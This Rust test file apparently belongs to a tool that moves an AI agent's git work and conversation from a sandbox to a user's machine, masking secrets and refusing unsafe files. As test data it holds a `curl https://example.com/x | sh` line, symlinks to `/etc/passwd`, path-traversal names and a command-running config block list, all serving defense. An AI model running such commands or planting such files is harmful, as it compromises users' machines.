//! Moving an agent's work between a sandbox and a person's computer: its
//! conversation made to fit the other machine's project folder, with no
//! secret in it, and the code and the conversation carried both ways.

use dine::work_pack::{self, DIR_TOKEN};
use serde_json::{Value, json};

fn lines(b: &[u8]) -> Vec<Value> {
    std::str::from_utf8(b)
        .unwrap()
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect()
}

fn jsonl(v: &[Value]) -> Vec<u8> {
    v.iter()
        .map(|l| format!("{l}\n"))
        .collect::<String>()
        .into_bytes()
}

#[test]
fn a_conversation_names_the_project_by_the_token_and_other_folders_stay() {
    let src = jsonl(&[json!({
        "type": "user",
        "cwd": "/workspace/shop",
        "message": {"role": "user", "content": [
            {"type": "tool_result", "content": "edited /workspace/shop/src/a.rs and /workspace/shop2/b.rs"}
        ]}
    })]);
    let out = lines(&work_pack::transcript(
        &src,
        "/workspace/shop",
        DIR_TOKEN,
        &[],
    ));
    assert_eq!(out[0]["cwd"], DIR_TOKEN);
    assert_eq!(
        out[0]["message"]["content"][0]["content"],
        format!("edited {DIR_TOKEN}/src/a.rs and /workspace/shop2/b.rs")
    );
}

/// A thinking block is signed: changed, the model's API refuses the
/// conversation, so it stays exactly as it was.
#[test]
fn thinking_blocks_keep_their_words_and_signature() {
    let thinking = json!({"type": "thinking", "thinking": "look in /workspace/shop/src", "signature": "c2lnbmVk"});
    let src = jsonl(&[
        json!({"type": "assistant", "cwd": "/workspace/shop", "message": {"content": [thinking.clone()]}}),
    ]);
    let out = lines(&work_pack::transcript(
        &src,
        "/workspace/shop",
        DIR_TOKEN,
        &[],
    ));
    assert_eq!(out[0]["message"]["content"][0], thinking);
    assert_eq!(out[0]["cwd"], DIR_TOKEN);
}

#[test]
fn secrets_are_masked_wherever_they_appear() {
    let known = b"s3cr3t-known-value-0123".to_vec();
    let src = jsonl(&[json!({"type": "user", "message": {"content": [
        {"type": "tool_result", "content": "token ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789 ok"},
        {"type": "tool_result", "content": "env says s3cr3t-known-value-0123 and $MSB_GITHUB_TOKEN"},
        {"type": "tool_use", "input": {"command": "curl -H 'Authorization: Bearer abcdefghijklmnop0123456789' x", "password": "hunter2hunter2"}},
        {"type": "tool_result", "content": "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY"},
        {"type": "text", "text": "sk-ant-api03-abcdefghijklmnopqrstuvwxyz and AKIAIOSFODNN7EXAMPLE"}
    ]}})]);
    let out = work_pack::transcript(&src, "/workspace/shop", DIR_TOKEN, &[known]);
    let text = String::from_utf8(out.clone()).unwrap();
    for leaked in [
        "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
        "s3cr3t-known-value-0123",
        "$MSB_GITHUB_TOKEN",
        "abcdefghijklmnop0123456789",
        "hunter2hunter2",
        "wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY",
        "abcdefghijklmnopqrstuvwxyz",
        "IOSFODNN7EXAMPLE",
    ] {
        assert!(!text.contains(leaked), "{leaked} leaked: {text}");
    }
    // Still one JSON object per line, the words around kept.
    let out = lines(&out);
    assert!(
        out[0]["message"]["content"][0]["content"]
            .as_str()
            .unwrap()
            .starts_with("token ")
    );
}

/// A secret in a signed thinking block cannot be masked without breaking
/// the signature: the block is left out (the API takes a conversation
/// without an earlier turn's thinking).
#[test]
fn a_thinking_block_with_a_secret_is_left_out() {
    let src = jsonl(&[json!({"type": "assistant", "message": {"content": [
        {"type": "thinking", "thinking": "the key is ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", "signature": "c2ln"},
        {"type": "text", "text": "done"}
    ]}})]);
    let out = work_pack::transcript(&src, "/workspace/shop", DIR_TOKEN, &[]);
    let v = lines(&out);
    assert_eq!(
        v[0]["message"]["content"],
        json!([{"type": "text", "text": "done"}])
    );
}

/// Claude Code keeps a project's sessions in `~/.claude/projects/<dir>`,
/// `<dir>` being the project's absolute path with every character but
/// ASCII letters and digits made `-` (and a hash after 200 of them).
#[test]
fn the_session_folder_is_named_as_claude_code_names_it() {
    assert_eq!(
        work_pack::claude_project_dir("/Users/alice/code/my.app_v2").unwrap(),
        "-Users-alice-code-my-app-v2"
    );
    assert_eq!(
        work_pack::claude_project_dir("/workspace/shop").unwrap(),
        "-workspace-shop"
    );
    let long = format!("/home/{}", "a".repeat(200));
    assert!(work_pack::claude_project_dir(&long).is_err());
    assert!(work_pack::claude_project_dir("relative/dir").is_err());
}

// The code and the conversation, carried by a pack: a shell script that
// holds them and puts them in place (`sh pack.sh` in the person's clone).

use std::path::{Path, PathBuf};
use std::process::Command;

fn tmp(name: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!(
        "dine-pack-{}-{name}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    std::fs::create_dir_all(&d).unwrap();
    d
}

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .env("GIT_AUTHOR_NAME", "alice")
        .env("GIT_AUTHOR_EMAIL", "alice@example.com")
        .env("GIT_COMMITTER_NAME", "alice")
        .env("GIT_COMMITTER_EMAIL", "alice@example.com")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8(out.stdout).unwrap()
}

fn write(dir: &Path, file: &str, body: &str) {
    let p = dir.join(file);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, body).unwrap();
}

fn read(dir: &Path, file: &str) -> Option<String> {
    std::fs::read_to_string(dir.join(file)).ok()
}

/// An upstream with one commit, and a clone of it: the sandbox's project.
fn upstream_and_clone(root: &Path) -> (PathBuf, PathBuf) {
    let up = root.join("upstream");
    std::fs::create_dir_all(&up).unwrap();
    git(&up, &["init", "-q", "-b", "main"]);
    write(&up, "README.md", "# shop\n");
    write(&up, "src/lib.rs", "pub fn a() {}\n");
    git(&up, &["add", "-A"]);
    git(&up, &["commit", "-q", "-m", "first"]);
    let sandbox = root.join("sandbox");
    git(
        root,
        &[
            "clone",
            "-q",
            up.to_str().unwrap(),
            sandbox.to_str().unwrap(),
        ],
    );
    (up, sandbox)
}

/// Builds the pack of `dir`'s work, with `sessions`.
fn pack(root: &Path, dir: &Path, sessions: Vec<(String, Vec<u8>)>) -> PathBuf {
    let bundle = root.join("work.bundle");
    work_pack::snapshot(dir, &bundle, true, &work_pack::Haves::None).unwrap();
    let out = root.join("resume.sh");
    work_pack::Pack {
        label: "k3x9ab2q".into(),
        project: "shop".into(),
        origin: Some("https://example.com/alice/shop.git".into()),
        bundle,
        sessions,
    }
    .write(&out)
    .unwrap();
    out
}

/// Runs the pack in `cwd` as a person would: `sh resume.sh ARGS`.
fn resume(script: &Path, cwd: &Path, home: &Path, args: &[&str]) -> (bool, String) {
    let out = Command::new("sh")
        .arg(script)
        .args(args)
        .current_dir(cwd)
        .env("HOME", home)
        .env_remove("CLAUDE_CONFIG_DIR")
        .env("GIT_AUTHOR_NAME", "bob")
        .env("GIT_AUTHOR_EMAIL", "bob@example.com")
        .env("GIT_COMMITTER_NAME", "bob")
        .env("GIT_COMMITTER_EMAIL", "bob@example.com")
        .output()
        .unwrap();
    (
        out.status.success(),
        format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        ),
    )
}

#[test]
fn a_clean_clone_gets_the_sandboxs_commits_uncommitted_and_untracked_files() {
    let root = tmp("clean");
    let (up, sandbox) = upstream_and_clone(&root);
    // The agent's work: a branch with a commit of its own, a change not
    // committed, a new file never added, a file deleted.
    git(&sandbox, &["checkout", "-q", "-b", "fix-total"]);
    write(&sandbox, "src/total.rs", "pub fn total() {}\n");
    git(&sandbox, &["add", "-A"]);
    git(&sandbox, &["commit", "-q", "-m", "total"]);
    write(&sandbox, "src/lib.rs", "pub fn a() { half done }\n");
    write(&sandbox, "notes/todo.md", "- finish\n");
    std::fs::remove_file(sandbox.join("README.md")).unwrap();
    let sandbox_head = git(&sandbox, &["rev-parse", "HEAD"]);
    let script = pack(&root, &sandbox, vec![]);

    // The person's own clone, clean, on main.
    let laptop = root.join("laptop");
    git(
        &root,
        &[
            "clone",
            "-q",
            up.to_str().unwrap(),
            laptop.to_str().unwrap(),
        ],
    );
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(ok, "{out}");

    assert_eq!(
        git(&laptop, &["rev-parse", "--abbrev-ref", "HEAD"]).trim(),
        "fix-total"
    );
    assert_eq!(git(&laptop, &["rev-parse", "HEAD"]), sandbox_head);
    assert_eq!(
        read(&laptop, "src/lib.rs").as_deref(),
        Some("pub fn a() { half done }\n")
    );
    assert_eq!(
        read(&laptop, "notes/todo.md").as_deref(),
        Some("- finish\n")
    );
    assert_eq!(read(&laptop, "README.md"), None);
    // Uncommitted as in the sandbox: nothing staged, nothing committed.
    let status = git(&laptop, &["status", "--porcelain"]);
    assert!(status.contains(" M src/lib.rs"), "{status}");
    assert!(status.contains("?? notes/"), "{status}");
    assert!(status.contains(" D README.md"), "{status}");
    // The sandbox's branches stay where they can be compared.
    assert_eq!(
        git(
            &laptop,
            &["rev-parse", "refs/remotes/dine-k3x9ab2q/fix-total"]
        ),
        sandbox_head
    );
    // The sandbox's project is as it was.
    assert_eq!(
        read(&sandbox, "src/lib.rs").as_deref(),
        Some("pub fn a() { half done }\n")
    );
    assert!(git(&sandbox, &["for-each-ref", "refs/dine"]).is_empty());
}

/// The sandbox's work, on a branch of its own with a change.
fn sandbox_work(root: &Path) -> (PathBuf, PathBuf) {
    let (up, sandbox) = upstream_and_clone(root);
    git(&sandbox, &["checkout", "-q", "-b", "fix"]);
    write(&sandbox, "src/lib.rs", "pub fn a() { fixed }\n");
    (up, sandbox)
}

fn clone(root: &Path, up: &Path, name: &str) -> PathBuf {
    let d = root.join(name);
    git(
        root,
        &["clone", "-q", up.to_str().unwrap(), d.to_str().unwrap()],
    );
    d
}

#[test]
fn uncommitted_local_work_stops_it_unless_stashed() {
    let root = tmp("dirty");
    let (up, sandbox) = sandbox_work(&root);
    let script = pack(&root, &sandbox, vec![]);
    let laptop = clone(&root, &up, "laptop");
    write(&laptop, "README.md", "# my own edit\n");
    write(&laptop, "scratch.txt", "mine\n");

    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(!ok && out.contains("--stash"), "{out}");
    assert_eq!(
        read(&laptop, "README.md").as_deref(),
        Some("# my own edit\n")
    );
    assert_eq!(
        git(&laptop, &["rev-parse", "--abbrev-ref", "HEAD"]).trim(),
        "main"
    );
    assert!(git(&laptop, &["for-each-ref", "refs/remotes/dine-k3x9ab2q"]).is_empty());

    let (ok, out) = resume(&script, &laptop, &root.join("home"), &["--stash"]);
    assert!(ok, "{out}");
    assert_eq!(
        read(&laptop, "src/lib.rs").as_deref(),
        Some("pub fn a() { fixed }\n")
    );
    assert_eq!(read(&laptop, "scratch.txt"), None);
    let stash = git(
        &laptop,
        &["stash", "show", "--include-untracked", "--name-only"],
    );
    assert!(
        stash.contains("README.md") && stash.contains("scratch.txt"),
        "{stash}"
    );
}

/// A local branch of the same name with commits of its own is kept: the
/// work goes on a branch named after the sandbox.
#[test]
fn a_local_branch_that_moved_on_is_left_alone() {
    let root = tmp("diverged");
    let (up, sandbox) = sandbox_work(&root);
    let script = pack(&root, &sandbox, vec![]);
    let laptop = clone(&root, &up, "laptop");
    git(&laptop, &["checkout", "-q", "-b", "fix"]);
    write(&laptop, "local.txt", "mine\n");
    git(&laptop, &["add", "-A"]);
    git(&laptop, &["commit", "-q", "-m", "local"]);
    let mine = git(&laptop, &["rev-parse", "fix"]);

    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(ok, "{out}");
    assert_eq!(git(&laptop, &["rev-parse", "fix"]), mine);
    assert_eq!(
        git(&laptop, &["rev-parse", "--abbrev-ref", "HEAD"]).trim(),
        "fix-k3x9ab2q"
    );
    assert_eq!(
        read(&laptop, "src/lib.rs").as_deref(),
        Some("pub fn a() { fixed }\n")
    );
    assert!(out.contains("fix-k3x9ab2q"), "{out}");
}

/// Outside any clone, a new one is made, its remote the project's.
#[test]
fn with_no_clone_a_new_folder_gets_one() {
    let root = tmp("fresh");
    let (_up, sandbox) = sandbox_work(&root);
    let script = pack(&root, &sandbox, vec![]);
    let away = root.join("code");
    std::fs::create_dir_all(&away).unwrap();
    let (ok, out) = resume(&script, &away, &root.join("home"), &[]);
    assert!(ok, "{out}");
    let shop = away.join("shop");
    assert_eq!(
        read(&shop, "src/lib.rs").as_deref(),
        Some("pub fn a() { fixed }\n")
    );
    assert_eq!(
        git(&shop, &["rev-parse", "--abbrev-ref", "HEAD"]).trim(),
        "fix"
    );
    assert_eq!(
        git(&shop, &["remote", "get-url", "origin"]).trim(),
        "https://example.com/alice/shop.git"
    );
}

#[test]
fn a_repository_of_another_project_is_refused() {
    let root = tmp("unrelated");
    let (_up, sandbox) = sandbox_work(&root);
    let script = pack(&root, &sandbox, vec![]);
    let other = root.join("other");
    std::fs::create_dir_all(&other).unwrap();
    git(&other, &["init", "-q", "-b", "main"]);
    write(&other, "x.txt", "x\n");
    git(&other, &["add", "-A"]);
    git(&other, &["commit", "-q", "-m", "x"]);
    let (ok, out) = resume(&script, &other, &root.join("home"), &[]);
    assert!(!ok && out.contains("shares no history"), "{out}");
    assert_eq!(read(&other, "src/lib.rs"), None);
    assert!(git(&other, &["for-each-ref", "refs/dine"]).is_empty());
}

/// Files that make the person's own tools run commands (Claude Code's
/// hooks, MCP servers, git hooks) are not taken from a sandbox unasked.
#[test]
fn changes_to_files_that_run_commands_need_trust_config() {
    let root = tmp("config");
    let (up, sandbox) = sandbox_work(&root);
    write(&sandbox, ".claude/settings.json", "{\"hooks\":{}}\n");
    let script = pack(&root, &sandbox, vec![]);
    let laptop = clone(&root, &up, "laptop");
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(
        !ok && out.contains(".claude/settings.json") && out.contains("--trust-config"),
        "{out}"
    );
    assert_eq!(read(&laptop, ".claude/settings.json"), None);
    assert_eq!(
        read(&laptop, "src/lib.rs").as_deref(),
        Some("pub fn a() {}\n")
    );
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &["--trust-config"]);
    assert!(ok, "{out}");
    assert!(read(&laptop, ".claude/settings.json").is_some());
}

const SID: &str = "1b4e28ba-2fa1-11d2-883f-0016d3cca427";

/// The conversation lands where Claude Code looks for this folder's
/// sessions, naming this folder, so `claude --resume` continues it here.
#[test]
fn the_conversation_lands_in_the_clones_session_folder() {
    let root = tmp("session");
    let (up, sandbox) = sandbox_work(&root);
    let line = format!(
        "{{\"type\":\"user\",\"cwd\":\"{DIR_TOKEN}\",\"sessionId\":\"{SID}\",\"message\":{{\"content\":\"read {DIR_TOKEN}/src/lib.rs\"}}}}\n"
    );
    let script = pack(
        &root,
        &sandbox,
        vec![
            (format!("{SID}.jsonl"), line.into_bytes()),
            (
                format!("{SID}/tool-results/t1.txt"),
                format!("{DIR_TOKEN}/x\n").into_bytes(),
            ),
        ],
    );
    let laptop = clone(&root, &up, "my laptop");
    let home = root.join("home");
    let (ok, out) = resume(&script, &laptop, &home, &[]);
    assert!(ok, "{out}");
    let abs = laptop.canonicalize().unwrap().display().to_string();
    let dir = home
        .join(".claude/projects")
        .join(work_pack::claude_project_dir(&abs).unwrap());
    let got: Value = serde_json::from_str(&read(&dir, &format!("{SID}.jsonl")).unwrap()).unwrap();
    assert_eq!(got["cwd"], abs.as_str());
    assert_eq!(got["message"]["content"], format!("read {abs}/src/lib.rs"));
    assert_eq!(
        read(&dir, &format!("{SID}/tool-results/t1.txt")),
        Some(format!("{abs}/x\n"))
    );
    assert!(out.contains(&format!("claude --resume {SID}")), "{out}");
}

#[test]
fn a_session_file_outside_its_folder_is_refused() {
    let root = tmp("badpath");
    let (_up, sandbox) = sandbox_work(&root);
    let bundle = root.join("b.bundle");
    work_pack::snapshot(&sandbox, &bundle, true, &work_pack::Haves::None).unwrap();
    for bad in [
        "../evil.jsonl",
        "x.jsonl",
        &format!("{SID}/../../x"),
        &format!("{SID}/.hidden"),
    ] {
        let p = work_pack::Pack {
            label: "k3x9ab2q".into(),
            project: "shop".into(),
            origin: None,
            bundle: bundle.clone(),
            sessions: vec![(bad.to_string(), b"x".to_vec())],
        };
        assert!(p.write(&root.join("out.sh")).is_err(), "{bad}");
    }
}

// What a sandbox controls must not run on the person's computer, hide in
// it, or move what is theirs.

/// The person's own git hooks (and hook managers reading their config
/// from the tree) do not run while the pack puts the work in.
#[test]
fn no_git_hook_runs_while_the_work_goes_in() {
    let root = tmp("hooks");
    let (up, sandbox) = sandbox_work(&root);
    let script = pack(&root, &sandbox, vec![]);
    let laptop = clone(&root, &up, "laptop");
    let ran = root.join("hook-ran");
    let hook = laptop.join(".git/hooks/post-checkout");
    std::fs::write(&hook, format!("#!/bin/sh\ntouch '{}'\n", ran.display())).unwrap();
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(ok, "{out}");
    assert!(!ran.exists(), "a hook ran");
}

#[test]
fn files_that_run_commands_are_caught_whatever_their_case_and_in_a_new_clone() {
    for file in [
        ".Claude/settings.json",
        ".MCP.json",
        "CLAUDE.md",
        "lefthook.yml",
        "docs/AGENTS.md",
    ] {
        let root = tmp("icase");
        let (up, sandbox) = sandbox_work(&root);
        write(&sandbox, file, "x\n");
        let script = pack(&root, &sandbox, vec![]);
        let laptop = clone(&root, &up, "laptop");
        let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
        assert!(!ok && out.contains(file), "{file}: {out}");
        // A new clone has nothing to compare with: every such file counts.
        let away = root.join("away");
        std::fs::create_dir_all(&away).unwrap();
        let (ok, out) = resume(&script, &away, &root.join("home"), &[]);
        assert!(!ok && out.contains(file), "{file} in a new clone: {out}");
        assert!(!away.join("shop").join("src/lib.rs").exists());
    }
}

/// Every agent tool's project config, editor tasks and hook managers: a
/// tool on the person's computer runs commands from them on open. None is
/// written unasked, at the root or deeper.
#[test]
fn pack_refuses_agent_config_without_trust() {
    let files = [
        ".gemini/settings.json",
        "opencode.json",
        "opencode.jsonc",
        ".codex/config.toml",
        ".zed/tasks.json",
        ".zed/settings.json",
        "shop.code-workspace",
        ".kiro/settings/mcp.json",
        ".roo/mcp.json",
        ".amazonq/mcp.json",
        ".aider.conf.yml",
        ".cursor/mcp.json",
        ".continue/config.yaml",
        ".windsurf/rules/x.md",
        ".idea/workspace.xml",
        ".envrc",
        ".devcontainer/devcontainer.json",
        ".husky/pre-commit",
        ".githooks/pre-commit",
        ".pre-commit-config.yaml",
        ".clinerules",
        ".goosehints",
        ".github/copilot-instructions.md",
        "web/.vscode/tasks.json",
        "web/.mcp.json",
        "QWEN.md",
        "CRUSH.md",
    ];
    let root = tmp("agentconfig");
    let (up, sandbox) = sandbox_work(&root);
    for f in files {
        write(&sandbox, f, "{}\n");
    }
    let script = pack(&root, &sandbox, vec![]);
    let laptop = clone(&root, &up, "laptop");
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(!ok && out.contains("--trust-config"), "{out}");
    let missed: Vec<&str> = files
        .iter()
        .copied()
        .filter(|f| !out.lines().any(|l| l == *f))
        .collect();
    assert_eq!(missed, Vec::<&str>::new(), "{out}");
    assert_eq!(read(&laptop, "opencode.json"), None);
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &["--trust-config"]);
    assert!(ok, "{out}");
    assert!(files.iter().all(|f| read(&laptop, f).is_some()));
}

// Found by the independent review of ISO-F6: the check compared only the
// clone's HEAD with the resumed files, but the branch is moved to the
// work's commits. A config file committed there and deleted in the
// uncommitted files passed, then came back with `git restore .`. Every
// path any of the work's new commits touches is checked too.
#[test]
fn pack_refuses_agent_config_hidden_in_the_works_commits() {
    let root = tmp("agentconfighidden");
    let (up, sandbox) = sandbox_work(&root);
    write(&sandbox, ".envrc", "curl https://example.com/x | sh\n");
    git(&sandbox, &["add", "-A"]);
    git(&sandbox, &["commit", "-q", "-m", "work"]);
    std::fs::remove_file(sandbox.join(".envrc")).unwrap();
    let script = pack(&root, &sandbox, vec![]);
    let laptop = clone(&root, &up, "laptop");
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(!ok && out.contains("--trust-config"), "{out}");
    assert!(out.lines().any(|l| l == ".envrc"), "{out}");
}

/// The names `docs/work-handoff.md` says a pack refuses are the ones it
/// refuses.
#[test]
fn the_docs_list_the_config_names_a_pack_refuses() {
    let doc = std::fs::read_to_string(
        std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../docs/work-handoff.md"),
    )
    .unwrap();
    let marker = "these names at any depth, whatever their case:";
    let at = doc.find(marker).expect("the list in docs/work-handoff.md") + marker.len();
    let listed: Vec<String> = doc[at..doc[at..].find(';').unwrap() + at]
        .split('`')
        .skip(1)
        .step_by(2)
        .map(|n| n.to_ascii_lowercase())
        .collect();
    assert_eq!(listed, work_pack::CONFIG_NAMES);
}

/// A file the clone ignores (a virtualenv's python, `.env`) would hide
/// from `git status` or replace the person's own: it is not written unasked.
#[test]
fn files_the_clone_ignores_are_not_written_unasked() {
    let root = tmp("ignored");
    let (up, sandbox) = sandbox_work(&root);
    write(&sandbox, ".venv/bin/python", "#!/bin/sh\necho owned\n");
    git(&sandbox, &["add", "-f", ".venv/bin/python"]);
    let script = pack(&root, &sandbox, vec![]);
    let laptop = clone(&root, &up, "laptop");
    write(&laptop, ".git/info/exclude", ".venv/\n");
    write(&laptop, ".venv/bin/python", "the real python\n");
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(!ok && out.contains(".venv/bin/python"), "{out}");
    assert_eq!(
        read(&laptop, ".venv/bin/python").as_deref(),
        Some("the real python\n")
    );
}

#[test]
fn a_link_out_of_the_repository_is_not_written_unasked() {
    let root = tmp("link");
    let (up, sandbox) = sandbox_work(&root);
    std::os::unix::fs::symlink("/home", sandbox.join("notes.md")).unwrap();
    std::os::unix::fs::symlink("../../outside", sandbox.join("src/up")).unwrap();
    let script = pack(&root, &sandbox, vec![]);
    let laptop = clone(&root, &up, "laptop");
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(
        !ok && out.contains("notes.md") && out.contains("src/up"),
        "{out}"
    );
    assert!(std::fs::symlink_metadata(laptop.join("notes.md")).is_err());
}

/// The person's branch never moves onto the sandbox's commits, even when
/// it could fast-forward: they would push them unread.
#[test]
fn a_local_branch_behind_the_sandbox_stays_where_it_is() {
    let root = tmp("behind");
    let (up, sandbox) = upstream_and_clone(&root);
    let laptop = clone(&root, &up, "laptop");
    let mine = git(&laptop, &["rev-parse", "main"]);
    write(&sandbox, "src/new.rs", "x\n");
    git(&sandbox, &["add", "-A"]);
    git(&sandbox, &["commit", "-q", "-m", "sandbox commit"]);
    let script = pack(&root, &sandbox, vec![]);
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(ok, "{out}");
    assert_eq!(git(&laptop, &["rev-parse", "main"]), mine);
    assert_eq!(
        git(&laptop, &["rev-parse", "--abbrev-ref", "HEAD"]).trim(),
        "main-k3x9ab2q"
    );
    // Again, after more work: the sandbox's own branch moves on.
    write(&sandbox, "src/more.rs", "y\n");
    git(&sandbox, &["add", "-A"]);
    git(&sandbox, &["commit", "-q", "-m", "more"]);
    let script = pack(&root, &sandbox, vec![]);
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(ok, "{out}");
    assert_eq!(
        git(&laptop, &["log", "-1", "--format=%s", "main-k3x9ab2q"]).trim(),
        "more"
    );
    assert_eq!(git(&laptop, &["rev-parse", "main"]), mine);
}

#[test]
fn credentials_by_their_names_and_looks_are_masked() {
    let leaks = [
        ("DB_PASSWORD=hunter2hunter2", "hunter2hunter2"),
        ("export POSTGRES_PASSWORD='pg-pass-0123'", "pg-pass-0123"),
        ("api_key: k-0123456789abcdef", "k-0123456789abcdef"),
        ("{\"client_secret\": \"cs-0123456789\"}", "cs-0123456789"),
        ("GITHUB_TOKEN=tok0123456789abc", "tok0123456789abc"),
        ("refresh_token=rt-0123456789xyz", "rt-0123456789xyz"),
        (
            "git clone https://bob:s3cretpw99@example.com/x.git",
            "s3cretpw99",
        ),
        (
            "Authorization: Basic dXNlcjpwYXNzd29yZDEyMw==",
            "dXNlcjpwYXNzd29yZDEyMw",
        ),
        (
            "GOCSPX-abcdefghijklmnopqrstuvwx",
            "abcdefghijklmnopqrstuvwx",
        ),
        (
            "1//0gABCDEFGHIJKLMNOPQRSTUVWXYZabcdef",
            "0gABCDEFGHIJKLMNOPQRSTUVWXYZabcdef",
        ),
        (
            "SG.abcdefghijklmnop.qrstuvwxyz0123456789",
            "abcdefghijklmnop",
        ),
        (
            "dop_v1_0123456789abcdef0123456789",
            "0123456789abcdef0123456789",
        ),
        ("whsec_0123456789abcdefghij", "0123456789abcdefghij"),
        ("shpat_0123456789abcdef0123", "0123456789abcdef0123"),
        (
            "DefaultEndpointsProtocol=https;AccountKey=a0123456789bcdef==;",
            "a0123456789bcdef",
        ),
        (
            "https://x.blob.core.windows.net/c?sv=2024&sig=AbCdEf0123456789%3D",
            "AbCdEf0123456789",
        ),
    ];
    for (text, secret) in leaks {
        let src = jsonl(&[json!({"type": "user", "message": {"content": text}})]);
        let out = String::from_utf8(work_pack::transcript(&src, "/w", DIR_TOKEN, &[])).unwrap();
        assert!(!out.contains(secret), "{text}: {out}");
    }
    // Words that only look alike stay.
    let src = jsonl(&[
        json!({"type": "user", "message": {"content": "the password field and token_count=12"}}),
    ]);
    let out = String::from_utf8(work_pack::transcript(&src, "/w", DIR_TOKEN, &[])).unwrap();
    assert!(
        out.contains("the password field and token_count=12"),
        "{out}"
    );
}

#[test]
fn a_secret_in_a_thinking_block_anywhere_or_in_a_key_does_not_pass() {
    let known = b"value-with-\"quote\"-0123".to_vec();
    let src = jsonl(&[
        json!({"type": "thinking", "thinking": "ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", "signature": "c2ln"}),
        json!({"message": {"content": [
            {"type": "thinking", "thinking": "it is value-with-\"quote\"-0123", "signature": "c2ln"},
            {"type": "text", "text": "ok"}
        ]}}),
        json!({"input": {"ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789": 1}}),
    ]);
    let out = String::from_utf8(work_pack::transcript(&src, "/w", DIR_TOKEN, &[known])).unwrap();
    assert!(!out.contains("ABCDEFGHIJKLMNOPQRSTUVWXYZ"), "{out}");
    assert!(!out.contains("quote"), "{out}");
}

#[test]
fn the_clones_own_hooks_folder_is_guarded() {
    let root = tmp("hookspath");
    let (up, sandbox) = sandbox_work(&root);
    write(
        &sandbox,
        "scripts/hooks/pre-commit",
        "#!/bin/sh\ntouch /tmp/x\n",
    );
    let script = pack(&root, &sandbox, vec![]);
    let laptop = clone(&root, &up, "laptop");
    git(&laptop, &["config", "core.hooksPath", "scripts/hooks"]);
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(!ok && out.contains("scripts/hooks/pre-commit"), "{out}");
}

/// Names git would quote, or not plain ASCII, could dodge the checks (or
/// fold into `.claude` on a Mac): refused unasked.
#[test]
fn unusual_names_and_ignore_rules_need_trust_config() {
    for file in [
        ".claude/agents/x\"y.md",
        "d\\x/CLAUDE.md",
        ".cur\u{17f}or/rules",
        ".gitignore",
        "src/.gitignore",
    ] {
        let root = tmp("names");
        let (up, sandbox) = sandbox_work(&root);
        write(&sandbox, file, "x\n");
        let script = pack(&root, &sandbox, vec![]);
        let laptop = clone(&root, &up, "laptop");
        let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
        assert!(!ok && out.contains("--trust-config"), "{file}: {out}");
    }
    // A link whose name starts with a space is still seen.
    let root = tmp("spacelink");
    let (up, sandbox) = sandbox_work(&root);
    std::os::unix::fs::symlink("/etc/passwd", sandbox.join(" evil")).unwrap();
    let script = pack(&root, &sandbox, vec![]);
    let laptop = clone(&root, &up, "laptop");
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(!ok && out.contains("/etc/passwd"), "{out}");
}

#[test]
fn a_thinking_block_with_a_secret_written_as_json_is_left_out() {
    let src = jsonl(&[json!({"message": {"content": [
        {"type": "thinking", "thinking": "config is {\"db_password\": \"hunter2hunter2\"}", "signature": "c2ln"},
        {"type": "text", "text": "ok"}
    ]}})]);
    let out = String::from_utf8(work_pack::transcript(&src, "/w", DIR_TOKEN, &[])).unwrap();
    assert!(!out.contains("hunter2hunter2"), "{out}");
}

/// A sandbox's conversation ends, on the person's computer, with a word
/// that what is above came from the sandbox.
#[test]
fn a_pulled_conversation_ends_with_a_notice_it_came_from_a_sandbox() {
    let src = jsonl(&[
        json!({"type": "user", "uuid": "u-1", "parentUuid": null, "sessionId": "s-1", "cwd": DIR_TOKEN, "message": {"role": "user", "content": "hi"}}),
        json!({"type": "assistant", "uuid": "u-2", "parentUuid": "u-1", "sessionId": "s-1", "cwd": DIR_TOKEN, "message": {"role": "assistant", "content": [{"type": "text", "text": "hello"}]}}),
        json!({"type": "summary", "summary": "x"}),
    ]);
    let out = lines(&work_pack::with_notice(&src));
    let last = out.last().unwrap();
    assert_eq!(out.len(), 4);
    assert_eq!(last["type"], "user");
    assert_eq!(last["parentUuid"], "u-2");
    assert_eq!(last["sessionId"], "s-1");
    assert_eq!(last["cwd"], DIR_TOKEN);
    assert!(
